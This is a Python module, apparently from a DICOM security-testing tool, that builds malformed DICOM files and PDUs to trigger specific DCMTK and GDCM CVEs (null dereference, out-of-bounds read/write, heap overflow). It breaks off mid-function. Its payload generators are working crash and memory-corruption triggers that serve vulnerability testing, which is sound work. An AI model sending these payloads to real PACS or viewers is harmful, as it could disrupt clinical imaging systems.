# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from .protocol import ProtocolAttacks

class _CVEAttacksPixel:

    # -------------------------------------------------------------------------
    # CVE-2022-2121: DCMTK NULL pointer dereference parsing a DICOM file
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2022_2121_null_deref() -> List[AttackResult]:
        """
        CVE-2022-2121: NULL pointer dereference in DCMTK (< 3.6.7) while
        processing a malformed DICOM file — a denial-of-service.

        Structural triggers: datasets that steer the parser onto a code path
        that dereferences an element/sequence pointer the file never actually
        provides. Deliverable as a file (DAST) or DCMTK parse-track seed.
        """
        results = []

        # Test 1: SQ element with a defined length of 0 — an empty sequence
        # where the parser may dereference the (absent) first item.
        ds = Dataset()
        ds / Element(0x0008, 0x1115, 'SQ', b'')   # Referenced Series Sequence, empty
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
        )
        results.append(AttackResult(
            name='cve_2022_2121_01_empty_defined_sequence',
            category='cve',
            payload=payload,
            description='Zero-length defined SQ where an item is expected',
            expected_behavior='Parser must null-check before dereferencing the '
                              'first sequence item',
            metadata={'cve': 'CVE-2022-2121', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'null-deref'}
        ))

        # Test 2: pixel-data SQ (encapsulated) with no Basic Offset Table item —
        # codecs that assume a BOT pointer may dereference null.
        data = struct.pack('<HH', 0x7FE0, 0x0010) + b'OB' + b'\x00\x00'
        data += struct.pack('<I', 0xFFFFFFFF)        # undefined length (encapsulated)
        data += struct.pack('<HH', 0xFFFE, 0xE0DD)   # sequence delim — no BOT, no fragments
        data += struct.pack('<I', 0)
        payload = DicomFile.build(
            data, sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
            transfer_syntax_uid='1.2.840.10008.1.2.4.50',  # JPEG Baseline (encapsulated)
        )
        results.append(AttackResult(
            name='cve_2022_2121_02_encapsulated_no_bot',
            category='cve',
            payload=payload,
            description='Encapsulated Pixel Data with neither Basic Offset Table '
                        'nor fragments',
            expected_behavior='Codec must null-check the offset table / first '
                              'fragment',
            metadata={'cve': 'CVE-2022-2121', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.4.50',
                      'structural_trigger': True, 'bug_class': 'null-deref'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2025-14607: DCMTK DcmByteString::makeDicomByteString m
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2025_14607_bytestring_corruption() -> List[AttackResult]:
        """
        CVE-2025-14607: memory corruption / out-of-bounds read in
        ``DcmByteString::newValueField`` / ``makeDicomByteString``
        (``dcmdata/libsrc/dcbytstr.cc``, DCMTK issue #1184, fixed in 3.7.0 by
        commit ``4c0e5c10079392c594d6a7abd95dd78ac0aa556a``).

        When a byte-string VR element (``LO``, ``CS``, ``PN``, ``SH``, ...) is
        received with an illegal odd ``lengthField``, ``newValueField()``
        allocated ``lengthField + 2`` bytes and set ``value[lengthField] = 0``
        without initializing ``value[lengthField + 1] = 0``. After
        ``postLoadValue()`` incremented ``lengthField`` to even,
        ``makeDicomByteString()`` padded ``value[old_lengthField]`` with ``' '``,
        overwriting the only NUL byte and leaving the string unterminated for
        ``getString()`` / ``strlen()`` / ``strcpy()``.

        File-deliverable (DAST) and a DCMTK parse-track seed.
        """
        results = []

        # Test 1: Study Description (LO) with an odd length (1 byte, 'A', no NUL)
        # using a genuine 16-bit Explicit VR header (no bogus 32-bit reserved
        # bytes that would read as length 0).
        ds = Dataset()
        ds._force_append(Element.raw(tag=0x00081030, vr=b'LO', value=b'A',
                                     length=1))  # Study Description, odd length 1
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
        )
        results.append(AttackResult(
            name='cve_2025_14607_01_huge_lo_length',
            category='cve',
            payload=payload,
            description='Study Description (LO) with odd length=1 ("A") so '
                        'pad-to-even overwrites value[1] without a NUL at value[2]',
            expected_behavior='DcmByteString::newValueField must NUL-terminate '
                              'both value[lengthField] and value[lengthField+1]',
            metadata={'cve': 'CVE-2025-14607', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'bug_class': 'memory-corruption',
                      'target_func': 'DcmByteString::newValueField / makeDicomByteString'}
        ))

        # Test 2: odd-length CS value — makeDicomByteString pads odd lengths to
        # even; a crafted odd length stresses that write.
        ds = Dataset()
        ds._force_append(Element.raw(tag=0x00080060, vr=b'CS', value=b'ABC',
                                     length=3))  # Modality, odd declared length
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
        )
        results.append(AttackResult(
            name='cve_2025_14607_02_odd_length_cs',
            category='cve',
            payload=payload,
            description='Modality (CS) with an odd declared length triggering '
                        'pad-to-even',
            expected_behavior='Padding logic must not leave the string '
                              'unterminated or write past the buffer',
            metadata={'cve': 'CVE-2025-14607', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'bug_class': 'memory-corruption',
                      'target_func': 'DcmByteString::newValueField / makeDicomByteString'}
        ))

        # Test 3: PN value packed with separators and an over-declared odd 16-bit
        # length (0xFFFF) to stress both odd-length padding and short-read handling.
        ds = Dataset()
        ds._force_append(Element.raw(tag=0x00100010, vr=b'PN',
                                     value=b'A^B^C^D^E', length=0xFFFF))
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
        )
        results.append(AttackResult(
            name='cve_2025_14607_03_pn_overdeclared',
            category='cve',
            payload=payload,
            description='Patient Name (PN) with odd 9-byte value and 0xFFFF '
                        'over-declared 16-bit length',
            expected_behavior='String normalisation must bound-check the declared '
                              'length and NUL-terminate odd-length buffers',
            metadata={'cve': 'CVE-2025-14607', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'bug_class': 'memory-corruption',
                      'target_func': 'DcmByteString::newValueField / makeDicomByteString'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2024-47796: DCMTK determineMinMax / nowindow OOB write
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2024_47796_determine_minmax_oob() -> List[AttackResult]:
        """
        CVE-2024-47796 (TALOS-2024-2122, commit ``89a6e399f1e17d08``): improper
        array-index validation in DCMTK ``dcmimgle`` (``DiMonoInputPixelTemplate``
        / ``nowindow``, DCMTK 3.6.8) leading to an out-of-bounds write.

        When ``InputCount < Count`` (stored Pixel Data has fewer pixels than
        ``Rows * Columns``), ``DiMonoInputPixelTemplate`` computed ``determineMinMax``
        over the ``InputCount`` pixels and then zero-filled (``zeroMem``) the
        remaining ``Count - InputCount`` pixels with ``0`` instead of
        ``Modality->getAbsMinimum()``. When ``getAbsMinimum() > 0`` (e.g.
        ``RescaleIntercept > 0``), the zero-filled tail holds values smaller
        than ``AbsMinimum`` / ``MinValue``, so ``nowindow``'s LUT index
        ``value - absmin`` underflows and writes before the allocated buffer.
        """
        def _img(bits_alloc, bits_stored, high_bit, pixel_repr, rows, cols,
                 pixel_bytes, rescale_intercept=None, rescale_slope=None):
            ds = Dataset()
            ds / Element(0x0008, 0x0060, 'CS', 'OT')             # Modality
            ds / Element(0x0028, 0x0002, 'US', 1)                # Samples per Pixel
            ds / Element(0x0028, 0x0004, 'CS', 'MONOCHROME2')    # Photometric
            ds / Element(0x0028, 0x0010, 'US', rows)             # Rows
            ds / Element(0x0028, 0x0011, 'US', cols)             # Columns
            ds / Element(0x0028, 0x0100, 'US', bits_alloc)       # Bits Allocated
            ds / Element(0x0028, 0x0101, 'US', bits_stored)      # Bits Stored
            ds / Element(0x0028, 0x0102, 'US', high_bit)         # High Bit
            ds / Element(0x0028, 0x0103, 'US', pixel_repr)       # Pixel Representation
            if rescale_intercept is not None:
                ds / Element(0x0028, 0x1052, 'DS', str(rescale_intercept))
            if rescale_slope is not None:
                ds / Element(0x0028, 0x1053, 'DS', str(rescale_slope))
            ds / Element.raw(tag=0x7FE00010, vr=b'OW', value=pixel_bytes)
            return DicomFile.build(
                ds.encode(implicit_vr=False),
                sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
                sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
            )

        results = []

        # Test 1: Bits Stored / High Bit exceed Bits Allocated — bit math used
        # to mask each sample indexes outside the value range.
        results.append(AttackResult(
            name='cve_2024_47796_01_bits_exceed_allocated',
            category='cve',
            payload=_img(bits_alloc=8, bits_stored=16, high_bit=31,
                         pixel_repr=1, rows=4, cols=4, pixel_bytes=b'\x80' * 32),
            description='Bits Stored=16 / High Bit=31 with Bits Allocated=8',
            expected_behavior='Renderer must validate bit fields before scanning '
                              'pixel min/max',
            metadata={'cve': 'CVE-2024-47796', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'oob-write',
                      'target_func': 'DiMonoInputPixelTemplate / determineMinMax'}
        ))

        # Test 2: InputCount (8 pixels) < Count (64x64 = 4096 pixels) with
        # RescaleIntercept=1024 and non-zero stored pixels so getAbsMinimum() is
        # 1024 while zeroMem fills the tail with 0 (< AbsMinimum), underflowing
        # the nowindow LUT index by -1024.
        results.append(AttackResult(
            name='cve_2024_47796_02_dimensions_exceed_pixels',
            category='cve',
            payload=_img(bits_alloc=16, bits_stored=16, high_bit=15,
                         pixel_repr=0, rows=64, cols=64,
                         pixel_bytes=b'\x10\x00' * 8,
                         rescale_intercept=1024, rescale_slope=1),
            description='Rows*Columns=4096 with 8 stored pixels and '
                        'RescaleIntercept=1024 so zeroMem tail (0) < AbsMinimum '
                        '(1024) underflows nowindow LUT indexing',
            expected_behavior='Renderer must fill missing pixels with '
                              'Modality->getAbsMinimum(), not 0',
            metadata={'cve': 'CVE-2024-47796', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'oob-write',
                      'target_func': 'DiMonoInputPixelTemplate / nowindow'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2024-52333: DCMTK determineMinMax improper array index -> OOB write
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2024_52333_determine_minmax_oob() -> List[AttackResult]:
        """
        CVE-2024-52333 (CVSS 3.1 7.8): improper array-index validation in
        DCMTK ``dcmimgle`` ``determineMinMax`` (DCMTK 3.6.8) leading to an
        out-of-bounds write.

        Sibling of CVE-2024-47796 in the same ``determineMinMax`` /
        ``nowindow`` path: a signed-pixel frame whose stored samples span a
        range wider than the LUT the renderer allocates for
        ``value - absmin`` drives the index outside the buffer. Distinct
        trigger shape from the 47796 InputCount<Count zeroMem underflow:
        here the stored values themselves (signed, with a RescaleSlope that
        widens the range) push the LUT index past its allocation.
        """
        def _img(bits_alloc, bits_stored, high_bit, pixel_repr, rows, cols,
                 pixel_bytes, rescale_intercept=None, rescale_slope=None):
            ds = Dataset()
            ds / Element(0x0008, 0x0060, 'CS', 'OT')             # Modality
            ds / Element(0x0028, 0x0002, 'US', 1)                # Samples per Pixel
            ds / Element(0x0028, 0x0004, 'CS', 'MONOCHROME2')    # Photometric
            ds / Element(0x0028, 0x0010, 'US', rows)             # Rows
            ds / Element(0x0028, 0x0011, 'US', cols)             # Columns
            ds / Element(0x0028, 0x0100, 'US', bits_alloc)       # Bits Allocated
            ds / Element(0x0028, 0x0101, 'US', bits_stored)      # Bits Stored
            ds / Element(0x0028, 0x0102, 'US', high_bit)         # High Bit
            ds / Element(0x0028, 0x0103, 'US', pixel_repr)       # Pixel Representation
            if rescale_intercept is not None:
                ds / Element(0x0028, 0x1052, 'DS', str(rescale_intercept))
            if rescale_slope is not None:
                ds / Element(0x0028, 0x1053, 'DS', str(rescale_slope))
            ds / Element.raw(tag=0x7FE00010, vr=b'OW', value=pixel_bytes)
            return DicomFile.build(
                ds.encode(implicit_vr=False),
                sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
                sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
            )

        results = []

        # Test 1: signed 16-bit frame spanning the full int16 range with a
        # RescaleSlope of 2, so value - absmin exceeds the LUT sized for the
        # stored range and indexes past the allocation.
        results.append(AttackResult(
            name='cve_2024_52333_01_signed_range_slope',
            category='cve',
            payload=_img(bits_alloc=16, bits_stored=16, high_bit=15,
                         pixel_repr=1, rows=4, cols=4,
                         pixel_bytes=struct.pack('<16h', *(
                             [-32768, -16384, -1, 0, 1, 16384, 32767, 32767] * 2)),
                         rescale_intercept=0, rescale_slope=2),
            description='Signed 16-bit samples spanning [-32768, 32767] with '
                        'RescaleSlope=2 so value-absmin overflows the LUT',
            expected_behavior='Renderer must bound-check the LUT index against '
                              'the allocated range before indexing',
            metadata={'cve': 'CVE-2024-52333', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'oob-write',
                      'target_func': 'DiMonoInputPixelTemplate / determineMinMax',
                      'cve_related': 'CVE-2024-47796'}
        ))

        # Test 2: unsigned 12-bit stored in 16-bit allocated, High Bit below
        # Bits Stored, so the mask/shift used to extract each sample drives
        # the index outside the min/max window computed from the raw bytes.
        results.append(AttackResult(
            name='cve_2024_52333_02_highbit_below_stored',
            category='cve',
            payload=_img(bits_alloc=16, bits_stored=12, high_bit=7,
                         pixel_repr=0, rows=4, cols=4,
                         pixel_bytes=b'\xff\xff' * 16,
                         rescale_intercept=0, rescale_slope=1),
            description='Bits Stored=12 with High Bit=7 (below Bits Stored) '
                        'and all-0xFF samples',
            expected_behavior='Renderer must validate High Bit against Bits '
                              'Stored before computing the min/max index range',
            metadata={'cve': 'CVE-2024-52333', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'oob-write',
                      'target_func': 'DiMonoInputPixelTemplate / determineMinMax',
                      'cve_related': 'CVE-2024-47796'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2015-8979 (+ CVE-2019-1010228 / CVE-2021-41689): DCMTK dcmnet/DUL
    # string-handling overflow on the wire
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2015_8979_dul_string_overflow() -> List[AttackResult]:
        """
        CVE-2015-8979: remote buffer overflow in DCMTK's DUL (dcmnet) network
        layer via overlong association fields — the lineage continued in
        CVE-2019-1010228 (association OOB write) and CVE-2021-41689
        (``DU_getStringDOElement`` buffer overflow). These are PDU/DIMSE-side
        string-length bugs: deliver as A-ASSOCIATE PDUs (DAST) or AFLNet seeds.
        """
        results = []

        # Reuse the protocol overlong-AE-title PDU and tag its CVE lineage.
        base = ProtocolAttacks.overlong_ae_title()
        results.append(AttackResult(
            name='cve_2015_8979_01_overlong_ae_title',
            category='cve',
            payload=base.payload,
            description='A-ASSOCIATE-RQ with AE title past the 16-byte field '
                        '(DUL string overflow)',
            expected_behavior='DUL must bound-copy fixed-width association fields',
            metadata={'cve': 'CVE-2015-8979',
                      'related_cve': 'CVE-2019-1010228, CVE-2021-41689',
                      'product': 'DCMTK', 'bug_class': 'buffer-overflow',
                      'target_func': 'DUL / DU_getStringDOElement'}
        ))

        # PDU whose declared length vastly exceeds the bytes that follow — the
        # DUL reader may copy past the receive buffer.
        pkt = DICOM(length=0x7FFFFFFF) / A_ASSOCIATE_RQ(
            called_ae_title='TARGET', calling_ae_title='ATTACKER')
        payload = raw(pkt)
        results.append(AttackResult(
            name='cve_2015_8979_02_oversized_pdu_length',
            category='cve',
            payload=payload,
            description='A-ASSOCIATE-RQ PDU declaring a ~2 GB length',
            expected_behavior='DUL must reconcile the PDU length with bytes '
                              'actually read',
            metadata={'cve': 'CVE-2015-8979',
                      'related_cve': 'CVE-2019-1010228',
                      'product': 'DCMTK', 'bug_class': 'buffer-overflow',
                      'target_func': 'DUL PDU reader'}
        ))

        return results

    # =========================================================================
    # GDCM codec CVEs (Cisco Talos) — crafted-.dcm pixel/codec triggers.
    #
    # GDCM (Grassroots DICOM) underpins a long tail of DICOM viewers and PACS,
    # so each payload is both a faithful GDCM reproduction AND a strong probe
    # for the same bug class in software that embeds GDCM-style codecs. The
    # viewer CVEs that share each class (MicroDicom, Sante, MedDream — whose
    # vendors publish no element-level root cause) are listed in
    # metadata['related_cve'] so a DAST run against those targets is traceable
    # without over-claiming a per-product reproduction.
    # =========================================================================

    @staticmethod
    def _image_part10(dataset_bytes: bytes, transfer_syntax: str,
                      sop_class: str = None) -> bytes:
        """Wrap explicit-VR-LE dataset bytes in a Part-10 file.

        The dataset is always encoded Explicit VR LE (only Pixel Data is
        compressed under an encapsulated transfer syntax), so the meta header
        advertises ``transfer_syntax`` while the element stream stays explicit.
        Ensures the four core UIDs required by strict storage SCPs
        (``SOPClassUID``, ``SOPInstanceUID``, ``StudyInstanceUID``, and
        ``SeriesInstanceUID``) are present in ascending tag order in the dataset.
        """
        effective_sop = sop_class or SECONDARY_CAPTURE_SOP_CLASS_UID
        from ..carrier import scan_dataset
        scanned, tail = scan_dataset(dataset_bytes, implicit_vr=False,
                                     little_endian=True)
        existing_tags = {e.tag for e in scanned}
        required = [
            (0x00080016, Element(0x0008, 0x0016, 'UI', effective_sop).encode()),
            (0x00080018, Element(0x0008, 0x0018, 'UI', DEFAULT_SOP_INSTANCE_UID).encode()),
            (0x0020000D, Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode()),
            (0x0020000E, Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode()),
        ]
        missing = [(tag, blob) for tag, blob in required
                   if tag not in existing_tags]
        if missing and scanned:
            out = bytearray()
            pending = list(missing)
            for elem in scanned:
                while pending and pending[0][0] < elem.tag:
                    out += pending.pop(0)[1]
                out += dataset_bytes[elem.start:elem.end]
            for _tag, blob in pending:
                out += blob
            out += dataset_bytes[tail:]
            dataset_bytes = bytes(out)

        df = DicomFile()
        df.set_meta(
            sop_class_uid=effective_sop,
            sop_instance_uid=DEFAULT_SOP_INSTANCE_UID,
            transfer_syntax=transfer_syntax,
        )
        df.dataset = dataset_bytes
        return df.encode()

    @staticmethod
    def _ds_bytes(elements: List[Element]) -> bytes:
        """Encode a list of Elements as an Explicit VR LE element stream."""
        return b''.join(e.encode(implicit_vr=False, little_endian=True)
                        for e in elements)

    @staticmethod
    def cve_2024_22391_gdcm_lut_setlut() -> List[AttackResult]:
        """
        CVE-2024-22391: heap buffer overflow in GDCM ``LookupTable::SetLUT``
        (fixed in GDCM 3.0.24; TALOS-2024-1924).

        SetLUT copies palette LUT data into a buffer sized from the Palette
        Color LUT Descriptor (0028,110x) without reconciling the descriptor's
        declared entry count / bits-per-entry against the actual LUT Data
        (0028,120x) length. A descriptor that disagrees with its data drives an
        out-of-bounds write. Same shape as the LUT/length-mismatch bugs in
        GDCM-derived viewers.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        # Descriptor declares 65536 entries (count field 0) at 16 bits, but the
        # Red/Green/Blue LUT Data are only a handful of bytes → SetLUT's sized
        # copy walks off the allocation.
        def _lut_dataset(count_field: int, bits: int, data_len: int) -> bytes:
            desc = struct.pack('<HHH', count_field, 0, bits)
            lut_data = (b'\x41\x42' * data_len)[:max(data_len, 2)]
            elems = [
                Element(0x0028, 0x0002, 'US', 1),                # SamplesPerPixel
                Element(0x0028, 0x0004, 'CS', 'PALETTE COLOR'),  # PhotometricInterp
                Element(0x0028, 0x0010, 'US', 4),                # Rows
                Element(0x0028, 0x0011, 'US', 4),                # Columns
                Element(0x0028, 0x0100, 'US', 8),                # BitsAllocated
                Element(0x0028, 0x0101, 'US', 8),                # BitsStored
                Element(0x0028, 0x0102, 'US', 7),                # HighBit
                Element(0x0028, 0x0103, 'US', 0),                # PixelRepresentation
                Element(0x0028, 0x1101, 'US', desc),             # Red LUT Descriptor
                Element(0x0028, 0x1102, 'US', desc),             # Green LUT Descriptor
                Element(0x0028, 0x1103, 'US', desc),             # Blue LUT Descriptor
                Element.raw(tag=0x00281201, vr='OW', value=lut_data),  # Red LUT Data
                Element.raw(tag=0x00281202, vr='OW', value=lut_data),  # Green LUT Data
                Element.raw(tag=0x00281203, vr='OW', value=lut_data),  # Blue LUT Data
                Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
            ]
            return CVEAttacks._ds_bytes(elems)

        results.append(AttackResult(
            name='cve_2024_22391_01_lut_descriptor_count_mismatch',
            category='cve',
            payload=CVEAttacks._image_part10(_lut_dataset(0x0000, 16, 4), EXPLICIT_LE),
            description='Palette Color LUT Descriptor declares 65536 16-bit '
                        'entries; LUT Data is 8 bytes',
            expected_behavior='SetLUT must size the copy from the actual LUT '
                              'Data length, not the descriptor',
            metadata={'cve': 'CVE-2024-22391', 'library': 'GDCM',
                      'bug_class': 'lut-bounds', 'target_func': 'LookupTable::SetLUT',
                      'target_field': '(0028,1101) Palette Color LUT Descriptor',
                      'related_cve': 'CVE-2024-25578'}
        ))

        # Descriptor says 8-bit entries but data is laid out for 16-bit (twice
        # the stride) — a second, independent SetLUT sizing disagreement.
        results.append(AttackResult(
            name='cve_2024_22391_02_lut_bits_stride_mismatch',
            category='cve',
            payload=CVEAttacks._image_part10(_lut_dataset(256, 8, 1024), EXPLICIT_LE),
            description='LUT Descriptor declares 8-bit entries; LUT Data sized '
                        'for 16-bit entries (stride mismatch)',
            expected_behavior='SetLUT must validate bits-per-entry against the '
                              'data length',
            metadata={'cve': 'CVE-2024-22391', 'library': 'GDCM',
                      'bug_class': 'lut-bounds', 'target_func': 'LookupTable::SetLUT',
                      'target_field': '(0028,1101) Palette Color LUT Descriptor'}
        ))

        return results

    @staticmethod
    def cve_2024_25569_gdcm_rawcodec_oob() -> List[AttackResult]:
        """
        CVE-2024-25569: out-of-bounds read in GDCM ``RAWCodec::DecodeBytes``
        (fixed in GDCM 3.0.24; TALOS-2024-1944).

        DecodeBytes ``memcpy``s a length derived from the image geometry
        (Rows × Columns × BitsAllocated/8 × SamplesPerPixel) without checking it
        against the actual Pixel Data (7FE0,0010) length, so an over-declared
        geometry reads past the source buffer. This is the canonical
        dimension-vs-pixeldata mismatch that the MicroDicom / Sante viewer
        memory-corruption CVEs also fall into.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        # Geometry implies 0x400 * 0x400 * 2 = 2 MiB; only 64 bytes are present.
        elems = [
            Element(0x0028, 0x0002, 'US', 1),                # SamplesPerPixel
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),    # PhotometricInterp
            Element(0x0028, 0x0010, 'US', 0x0400),           # Rows
            Element(0x0028, 0x0011, 'US', 0x0400),           # Columns
            Element(0x0028, 0x0100, 'US', 16),               # BitsAllocated
            Element(0x0028, 0x0101, 'US', 16),               # BitsStored
            Element(0x0028, 0x0102, 'US', 15),               # HighBit
            Element(0x0028, 0x0103, 'US', 0),                # PixelRepresentation
            Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 64),
        ]
        return [AttackResult(
            name='cve_2024_25569_01_raw_geometry_exceeds_pixeldata',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
            description='Rows×Columns×BitsAllocated imply 2 MiB but Pixel Data is '
                        '64 bytes (RAW decode reads past the buffer)',
            expected_behavior='RAWCodec must bound the copy by the Pixel Data '
                              'length, not the declared geometry',
            metadata={'cve': 'CVE-2024-25569', 'library': 'GDCM',
                      'bug_class': 'length-mismatch',
                      'target_func': 'RAWCodec::DecodeBytes',
                      'target_field': '(7FE0,0010) Pixel Data vs (0028,0010/0011)',
                      'related_cve': 'CVE-2024-22100, CVE-2025-35975, CVE-2025-36521'}
        )]

    @staticmethod
    def cve_2025_48429_gdcm_rle_numsegments() -> List[AttackResult]:
        """
        CVE-2025-48429: out-of-bounds read in GDCM ``RLECodec::DecodeByStreams``
        (GDCM 3.0.24; TALOS-2025-2214).

        The RLE header is a fixed 64-byte structure: a 32-bit Number-Of-Segments
        followed by 15 32-bit segment offsets (``Offset[15]``). DecodeByStreams
        loops over the declared segment count and indexes ``Offset[]`` — a count
        greater than 15 indexes past the fixed array. We declare 16+ segments.
        """
        RLE_LOSSLESS = '1.2.840.10008.1.2.5'
        results = []

        for n_segments in (16, 0xFFFF):
            # RLE header: NumberOfSegments + 15 offset slots (PS3.5 Annex G).
            header = struct.pack('<I', n_segments)
            header += b''.join(struct.pack('<I', 64 + i * 8) for i in range(15))
            rle_body = header + b'\x00\x80' * 32  # token + literal run filler
            epd = EncapsulatedPixelData(transfer_syntax=RLE_LOSSLESS)
            epd.clear_offset_table()
            epd.add_fragment(rle_body)
            pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                     value=epd.encode(), length=0xFFFFFFFF)
            elems = [
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 8),
                Element(0x0028, 0x0011, 'US', 8),
                Element(0x0028, 0x0100, 'US', 8),
                Element(0x0028, 0x0101, 'US', 8),
                Element(0x0028, 0x0102, 'US', 7),
                Element(0x0028, 0x0103, 'US', 0),
                pixel_elem,
            ]
            results.append(AttackResult(
                name=f'cve_2025_48429_{n_segments:#06x}_rle_numsegments',
                category='cve',
                payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems),
                                                 RLE_LOSSLESS),
                description=f'RLE header declares {n_segments} segments; only 15 '
                            'offset slots exist',
                expected_behavior='RLE decoder must reject NumberOfSegments > 15',
                metadata={'cve': 'CVE-2025-48429', 'library': 'GDCM',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': RLE_LOSSLESS,
                          'bug_class': 'oob-read',
                          'target_func': 'RLECodec::DecodeByStreams',
                          'target_field': 'RLE header NumberOfSegments'}
            ))

        return results

    @staticmethod
    def cve_2024_22373_gdcm_jpeg2000_oob() -> List[AttackResult]:
        """
        CVE-2024-22373: out-of-bounds write in GDCM
        ``JPEG2000Codec::DecodeByStreamsCommon`` (GDCM 3.0.23; fixed 3.0.24;
        TALOS-2024-1935).

        The decoder trusts the JPEG 2000 codestream's own SIZ dimensions over
        the DICOM header's Rows/Columns. A codestream whose SIZ Xsiz/Ysiz exceed
        the header geometry decodes more samples than the header-sized buffer
        holds → OOB write.
        """
        JPEG2000 = '1.2.840.10008.1.2.4.90'  # JPEG 2000 Image Compression (Lossless)

        # Minimal J2K codestream: SOC + SIZ marker with oversized Xsiz/Ysiz.
        soc = b'\xFF\x4F'
        # SIZ (FF51): Lsiz, Rsiz, Xsiz, Ysiz, XOsiz, YOsiz, XTsiz, YTsiz,
        # XTOsiz, YTOsiz, Csiz, then one component (Ssiz, XRsiz, YRsiz).
        siz_body = struct.pack('>H', 0)            # Rsiz
        siz_body += struct.pack('>I', 0x00010000)  # Xsiz = 65536 (>> header 16)
        siz_body += struct.pack('>I', 0x00010000)  # Ysiz = 65536
        siz_body += struct.pack('>IIII', 0, 0, 0x00010000, 0x00010000)  # offsets/tiles
        siz_body += struct.pack('>II', 0, 0)       # XTOsiz, YTOsiz
        siz_body += struct.pack('>H', 1)           # Csiz = 1 component
        siz_body += bytes([7, 1, 1])               # Ssiz(8-bit), XRsiz, YRsiz
        siz = b'\xFF\x51' + struct.pack('>H', len(siz_body) + 2) + siz_body
        codestream = soc + siz + b'\xFF\xD9'       # ... EOC

        epd = EncapsulatedPixelData(transfer_syntax=JPEG2000)
        epd.clear_offset_table()
        epd.add_fragment(codestream)
        pixel_elem = Element.raw(tag=0x7FE00010, vr='OB',
                                 value=epd.encode(), length=0xFFFFFFFF)
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 16),   # header Rows  = 16
            Element(0x0028, 0x0011, 'US', 16),   # header Cols  = 16
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            pixel_elem,
        ]
        return [AttackResult(
            name='cve_2024_22373_01_jpeg2000_siz_exceeds_header',
            category='cve',
            payload=CVEAttacks._image_part10(CVEAttacks._ds_bytes(elems), JPEG2000),
            description='JPEG 2000 SIZ declares 65536×65536; DICOM header is '
                        '16×16 (decode overruns the header-sized buffer)',
            expected_behavior='Decoder must reconcile SIZ dimensions with the '
                              'DICOM Rows/Columns before allocating',
            metadata={'cve': 'CVE-2024-22373', 'library': 'GDCM',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': JPEG2000,
                      'bug_class': 'oob-write',
                      'target_func': 'JPEG2000Codec::DecodeByStreamsCommon',
                      'target_field': 'JPEG2000 SIZ Xsiz/Ysiz vs (0028,0010/0011)'}
        )]

    @staticmethod
    def cve_2025_52582_gdcm_overlay_oob() -> List[AttackResult]:
        """
        CVE-2025-52582: out-of-bounds read in GDCM
        ``Overlay::GrabOverlayFromPixelData`` (GDCM 3.0.24; TALOS-2025-2211).

        When an overlay is embedded in the high bits of Pixel Data, GDCM walks
        ``end = array + ovlength * 8`` from Overlay Rows/Columns (60xx,0010/0011)
        without checking that ``ovlength`` fits the actual pixel buffer, so an
        over-declared overlay geometry reads past the allocation.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        elems = [
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
